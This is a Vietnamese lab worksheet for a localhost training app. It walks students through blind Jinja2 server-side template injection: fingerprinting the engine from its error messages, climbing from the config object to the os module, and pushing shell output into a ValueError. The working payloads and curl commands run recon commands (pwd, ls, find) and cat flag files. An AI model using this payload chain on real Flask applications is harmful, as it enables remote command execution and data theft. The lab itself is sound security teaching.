# CP2 — Vận dụng: fingerprint engine, leo tới `os`, đọc flag qua kênh lỗi

> Lab: `lab01-successful-errors` · Site mục tiêu: MangaVerse (`http://localhost:5000`)
> Bloom: Vận dụng (Apply) · Thời lượng: 45–60 phút · Công cụ: Burp Suite (hoặc `curl`)
> Cần trước: `CP1-Understand.md` (hiểu blind SSTI + kênh lỗi `str(e)`) · Tiếp theo: `CP3-Analyze.md`
> An toàn: Lab chỉ chạy trên `localhost` trong Docker. Flag là giả. Mọi kỹ thuật ở đây chỉ dùng trong phạm vi lab này.

---

## Mục tiêu

CP1 đã hiểu vì sao lỗi là kênh rò. CP2 là bước làm được: biến hiểu biết đó thành một chuỗi khai thác chạy được lệnh và tự lấy flag. Hết CP2, bạn phải:

1. Fingerprint đúng engine bằng chữ ký lỗi (vì output bị nuốt, không fingerprint bằng output được).
2. Dựng được cỗ máy exfil: leo từ một object vô hại tới `os`, rồi ép output lệnh vào chính thông báo lỗi.
3. Tự định vị rồi `cat` hai flag — không dùng đường dẫn cho sẵn.

Tiêu chí đạt: fingerprint đúng engine và trích xuất được ít nhất một flag qua `ValueError`, kèm ảnh phản hồi làm bằng chứng. Payload chỉ là hệ quả — phần giải thích cơ chế quan trọng hơn.

---

## Chuẩn bị — chuyển sang Burp Repeater

Trỏ proxy trình duyệt vào Burp (`127.0.0.1:8080`), hoặc dùng Burp embedded browser. Mục tiêu là HTTP localhost nên không cần cài CA cert. Bắt request `/render?content=...` trong Proxy history → chuột phải → Send to Repeater (`Ctrl+R`). Từ đây chỉ sửa tham số `content`, bấm Send, đọc Response.

---

## Câu hỏi 1 — Đây là template engine nào? (Đọc "ngôn ngữ của lỗi")

Trước khi khai thác, ta cần biết mình đối mặt với engine gì: Jinja2 (Python)? Twig (PHP)? Freemarker (Java)? Cách khai thác khác nhau hoàn toàn.

Cách fingerprint kinh điển là nhìn output — ví dụ `{{7*7}}` ra `49` là engine dạng expression, còn `{{7*'7'}}` ra `7777777` là đặc trưng Python/Jinja2. Nhưng ở đây ta mù: output bị nuốt (đã thấy ở CP1). Nên phải đổi chiến thuật, fingerprint bằng chữ ký của lỗi. Gửi lần lượt vài payload thăm dò trong Repeater rồi đọc lời lẽ của lỗi.

> Dự đoán trước khi thử. Nếu backend là Python/Jinja2, delimiter `{{ }}` và `{% %}` sẽ có ý nghĩa, còn `${...}` (Java) hay `<%= %>` (Ruby/JS) thì vô nghĩa. Và khi nổ, lỗi sẽ mang tên kiểu dữ liệu của Python (`int`, `str`, `ZeroDivisionError`...).

Bảng tra đầy đủ nằm ở Phụ lục A; đây là hai bằng chứng quyết định:

- `{% bad %}` → `500` với `Encountered unknown tag 'bad'.` Đây là cách nói riêng của Jinja2. (Django sẽ nói `Invalid block tag`; Twig sẽ nói `Unknown "bad" tag`.)
- `{{ 7/'0' }}` → `500` với `unsupported operand type(s) for /: 'int' and 'str'`. Cụm `'int' and 'str'` là TypeError gốc của Python, không engine PHP/Java nào phát ra như vậy.

Chốt Câu hỏi 1: delimiter `{{ }}`/`{% %}` có tác dụng, và lỗi nói bằng "tiếng Python" ⇒ engine là Jinja2 chạy trên Python. Bài học blind: ngôn ngữ của lỗi tố cáo backend — ta chốt được engine mà chưa hề thấy một dòng output "thành công" nào.

---

## Câu hỏi 2 — Từ một biến vô hại tới lệnh shell: leo cầu thang gadget

Đây là phần đáng giá nhất của CP2. Mục tiêu là hiểu cơ chế để tự dựng payload khi gặp môi trường khác, không phải học thuộc một chuỗi.

Vấn đề: Jinja2 chỉ cho ta vài biến sống trong template (như `config` — object cấu hình của Flask). Nó không đưa sẵn `os` hay hàm chạy lệnh. Vậy làm sao từ `config` với tới `os.popen`? Câu trả lời nằm ở một cơ chế của Python: mọi object đều có cửa hậu đi lên lớp và module định nghĩa ra nó. Ta leo từng nấc:

1. `config` — điểm xuất phát: một object bình thường Jinja đưa cho ta.
2. `config.__class__` — mọi object đều biết lớp của nó. Bước này đưa ta từ một instance lên tới lớp `Config`.
3. `.__init__` — hàm khởi tạo của lớp. Điểm mấu chốt: trong Python, mọi hàm đều mang theo một cuốn sổ tay `.__globals__` — chính là bảng biến toàn cục của file đã định nghĩa ra hàm đó.
4. `.__globals__` — mở cuốn sổ ấy ra. Hàm `Config.__init__` được định nghĩa trong `flask/config.py`, mà file đó có `import os` ở đầu. Nên `os` nằm sẵn trong `__globals__` này.
5. `['os']` — lấy module `os` ra khỏi cuốn sổ.
6. `.popen('lệnh').read()` — chạy lệnh shell và đọc kết quả.

Ghép lại thành đường đi:

```
config → __class__ → __init__ → __globals__ → ['os'] → popen(cmd).read()
```

Đường đi trên không phải cheat sheet để học thuộc. Nó minh họa một nguyên lý: một tham chiếu object sống trong template chính là cánh cửa mở ra toàn bộ runtime của ứng dụng. Từ bất kỳ object nào, ta có thể leo `__class__ → __mro__ → __subclasses__ → ...` hoặc `__init__ → __globals__ → ...` để chạm tới các module nguy hiểm. `config...__globals__['os']` chỉ là một con đường; `''.__class__.__mro__[1].__subclasses__()` là một con đường khác cũng tới đích. Hiểu nguyên lý "leo instance → class → module → import nguy hiểm" thì ta tự chế payload cho mọi tình huống, không cần chép.

### Mảnh ghép còn lại: nhét output vào body lỗi

Ta có lệnh chạy được, nhưng nhớ là mình mù — payload chạy trơn tru thì output lại bị nuốt (CP1). Cần một mẹo: ép output của lệnh trở thành nguyên nhân gây lỗi, để nó lọt vào `str(e)`. Mẹo dùng ở đây là `[].index(x)`.

`[].index(x)` nghĩa là "tìm phần tử `x` trong danh sách rỗng". Danh sách rỗng chẳng chứa gì → Python ném `ValueError` với thông báo `'<đúng nội dung của x>' is not in list`. Nếu `x` là output của lệnh shell, thì output đó bị in nguyên văn vào thông báo lỗi → chui vào `str(e)` → hiện ra trong body `500`. Nói ngắn gọn: `[].index()` là cái phễu biến "kết quả lệnh" thành "nội dung của một exception có thể đọc được".

Payload hoàn chỉnh (chỉ đổi phần lệnh trong `popen('...')`):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('LỆNH').read()) }}
```

Chốt Câu hỏi 2: ta ghép hai ý tưởng — leo object để chạm `os`, và dùng `[].index()` để ép output thành lỗi đọc được — thành một cỗ máy chạy được lệnh tùy ý và đọc kết quả qua kênh lỗi.

---

## Câu hỏi 3 — Flag nằm ở đâu? (Recon — không cho sẵn đường dẫn)

Ta đã có RCE, nhưng chưa ai nói flag nằm đâu. Một pentester thật không có đáp án — họ phải tự dò. Giờ ta đổi phần `LỆNH` thành các lệnh trinh sát, mỗi lệnh thu hẹp dần vùng tìm kiếm, đi theo bốn nấc:

1. Mình đang ở đâu, quyền gì? → `pwd`, `id`. Kết quả: `/app` và `uid=0(root)`. Ta đứng ở `/app`, chạy dưới quyền root — đọc được gần như mọi thứ.
2. Thư mục hiện tại có gì? → `ls -la /app`. Thấy một thư mục lạ: `secret/`. Đáng ngờ.
3. Trong `secret/` có gì? → `ls -la /app/secret`. Lộ ra `flag_task2.txt`. Đây là path flag thứ nhất.
4. Còn flag nào ngoài `/app` không? → `find / -name "*flag*" 2>/dev/null`. Kết quả: `/app/secret/flag_task2.txt` và `/flag_rce.txt`. Flag RCE nằm ở gốc filesystem (`/`), ngoài `/app` — nếu chỉ `ls` trong `/app` thì đã bỏ sót.

Ba payload recon tương ứng (URL-encode trước khi gửi — trong Burp: bôi đen → `Ctrl+U`):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('pwd').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('ls -la /app').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('find / -name "*flag*" 2>/dev/null').read()) }}
```

Vì sao `find` moi được nhiều dòng: `ValueError` in nguyên văn chuỗi `x`, kể cả khi `x` dài nhiều dòng (có `\n`). Nên output nhiều dòng của `ls`/`find` vẫn lọt trọn vào `'...' is not in list`. Oracle này không bị giới hạn một dòng.

Hai đường recon thay thế đáng biết:

- Thuần Python, không cần shell: `[].index(config.__class__.__init__.__globals__['os'].listdir('.'))` → ép `ValueError` in ra danh sách file trong thư mục hiện tại bằng chính module `os` vừa leo tới.
- Đọc code: `cat /app/app.py` — comment đầu file source thường liệt kê luôn vị trí các flag.

Chốt Câu hỏi 3: ta tự định vị hai flag qua chính kênh lỗi, không dựa vào đường dẫn cho sẵn — đúng tinh thần recon thật.

---

## Câu hỏi 4 — Lấy flag (Exfil)

Giờ chỉ việc `cat` đúng những path vừa tìm được ở Câu hỏi 3 (không phải hằng số ai đó đưa sẵn):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /app/secret/flag_task2.txt').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}
```

Response là nguyên văn server trả — không tô vẽ, ta tự soi flag trong body `500`:

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
...
<pre>Error: 'FLAG{RCE_0wn3d_09c52bcf9b98}' is not in list</pre>
```

Payload đầu cho ra `FLAG{SSTI_BASIC_...}` (task2); payload sau cho ra `FLAG{RCE_0wn3d_...}` (task3).

Về cờ theo MSSV (tùy chọn): phần đuôi cờ (sau prefix) là HMAC theo `MSSV` — dựng lab với `MSSV=...` thì cờ mang dấu riêng, không đặt thì dùng mặc định (`09c52bcf9b98` ở trên chỉ là của môi trường mặc định). Đây là cá nhân hóa, không phải cơ chế chống gian lận (secret nằm công khai trong repo). Cờ `cat` được cũng là cờ dùng để tự kiểm ở `/check`.

### Fallback với curl

```bash
# fingerprint (ép lỗi 500)
curl -s "http://localhost:5000/render?content=%7B%7B7/%270%27%7D%7D"

# recon: mình đang ở đâu
curl -sG "http://localhost:5000/render" --data-urlencode \
  "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('pwd').read()) }}"

# tìm path flag
curl -sG "http://localhost:5000/render" --data-urlencode \
  "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('find / -name \"*flag*\" 2>/dev/null').read()) }}"

# exfil
curl -sG "http://localhost:5000/render" --data-urlencode \
  "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}"
```

---

## Kiểm chứng tự động

Không muốn làm tay từng bước, có script kiểm chứng nhanh:

```bash
./script.sh run
# → evidence/insecure/summary.json:
#   engineLeaked / sstiLeak / rceLeak / errorLeaked = true
```

Bốn cờ này tương ứng những điều ta đã chứng minh: nhận diện được engine, rò được flag SSTI, rò được flag RCE, và xác nhận kênh lỗi đúng là kênh rò.

---

## Bài nộp (CP2)

Bài nộp là ảnh chụp Burp Repeater của toàn bộ quá trình khai thác (không phải chỉ mỗi cái flag), thể hiện được:

1. Fingerprint — một payload chữ-ký-lỗi (`{% bad %}` hoặc `{{ 7/'0' }}`) cho thấy engine là Jinja2/Python.
2. Một bước recon (`pwd` / `ls` / `find`) cho thấy ta tự định vị path flag qua kênh lỗi.
3. Hai flag `FLAG{SSTI_BASIC_...}` (task2) và `FLAG{RCE_0wn3d_...}` (task3) sau khi `cat` đúng path đó.

Kèm một đoạn giải thích "tại sao" (3–5 câu): ô search đưa input vào `render_template_string` nên chuỗi bị chạy như Jinja2; render thành công bị nuốt (blind); `str(e)` biến mọi exception thành kênh rò; và `[].index(<data>)` ép `ValueError` để nhét output lệnh vào chính thông báo lỗi.

Tự kiểm (tùy chọn): dán cờ vừa rò vào endpoint tự chấm — `GET /check/task2?flag=FLAG{SSTI_BASIC_...}` → `✅ CORRECT — task2: +30đ` (tương tự `task3`). Chỉ để tự xác nhận đã đọc đúng cờ; không thay cho ảnh chụp quá trình.

Tiêu chí chấm: phần "tại sao" quan trọng hơn phần payload. Một bài chép đúng payload nhưng không giải thích được cơ chế thì chưa đạt CP2.

Tiếp theo: `CP3-Analyze.md` — endpoint có lọc blacklist; ta phân tích và né nó.

---

## Câu hỏi thảo luận (CP2)

1. `[].index(x)` khác gì các oracle khác như `ZeroDivisionError` hay `KeyError` về khả năng nhét dữ liệu vào thông báo lỗi? Oracle nào cho ta đọc được nhiều byte nhất, và vì sao?
2. Ngoài `config`, hãy kể một điểm xuất phát khác trong context Jinja2 mặc định (gợi ý: `request`, `''`, `lipsum`) và phác đường leo tới `os` từ nó.
3. Nếu `find` bị chặn hoặc không có, còn cách recon nào khác để định vị flag chỉ bằng module `os` (gợi ý: `listdir`, `walk`, đọc `/proc`)?

---

## Phụ lục A — Tra cứu nhanh

Bảng dưới đây để tra khi làm, không phải để đọc theo trình tự. Mạch học nằm ở phần thân bài.

### A.1 — Fingerprint engine bằng chữ ký lỗi (vì blind)

| Payload `content=` | Response | Suy ra |
| --- | --- | --- |
| `{{7*7}}`, `{{7*'7'}}` | `200` (nuốt output) | Không fingerprint được bằng output → dùng chữ ký lỗi |
| `${7*7}`, `<%= 7*7 %>` | `200`, không lỗi | Engine không dùng `${}`/`<%=` → loại Freemarker/Thymeleaf (Java), ERB/EJS (Ruby/JS) |
| `{{` (thiếu đóng) | `500` `unexpected 'end of template'` | Delimiter `{{ }}` + cách nói của Jinja2 |
| `{% bad %}` | `500` `Encountered unknown tag 'bad'.` | Chữ ký Jinja2 (Django: `Invalid block tag`; Twig: `Unknown "bad" tag`) |
| `{{7/'0'}}` | `500` `unsupported operand ... 'int' and 'str'` | TypeError gốc Python → backend Python → loại Twig (PHP) |
| `{{7/0}}` | `500` `division by zero` | `ZeroDivisionError` của Python |

Chốt: delimiter `{{ }}`/`{% %}` có tác dụng và lỗi nói "tiếng Python" ⇒ Jinja2 (Python).

### A.2 — Cỗ máy exfil qua kênh lỗi

| Mảnh ghép | Vai trò |
| --- | --- |
| `config.__class__.__init__.__globals__['os']` | Leo từ object sống tới module `os` (chạy lệnh) |
| `.popen('cmd').read()` | Chạy lệnh shell, đọc output dạng chuỗi |
| `[].index(<chuỗi>)` | Ép `ValueError`, in nguyên văn chuỗi vào thông báo lỗi (kể cả nhiều dòng) |
| `str(e)` trong app | Bê thông báo lỗi đó vào body `500` để attacker đọc |

### A.3 — Lộ trình recon (thu hẹp dần vùng tìm)

| Lệnh trong `popen('...')` | Trả về | Ý nghĩa |
| --- | --- | --- |
| `pwd`, `id` | `/app` · `uid=0(root)` | Đang ở `/app`, chạy root |
| `ls -la /app` | thấy `secret/` | Có thư mục đáng ngờ |
| `ls -la /app/secret` | `flag_task2.txt` | Path flag SSTI |
| `find / -name "*flag*" 2>/dev/null` | `/app/secret/flag_task2.txt` · `/flag_rce.txt` | Flag RCE nằm ngoài `/app` |

### A.4 — Checklist PASS (dùng để tự chấm)

| Kiểm tra | PASS khi thấy | Chứng minh điều gì |
| --- | --- | --- |
| `{{ 7*'7' }}` | `200`, không lỗi | Render thành công bị nuốt → blind |
| `{{ 7/'0' }}` | `500` + `'int' and 'str'` | Backend Python/Jinja2 |
| Recon `pwd`/`find` | `500` + `/app` · `/flag_rce.txt` | Tự định vị path qua kênh lỗi |
| Exfil `cat` | `500` + `FLAG{SSTI_BASIC...}` / `FLAG{RCE_0wn3d...}` | Đọc đúng path vừa tìm |
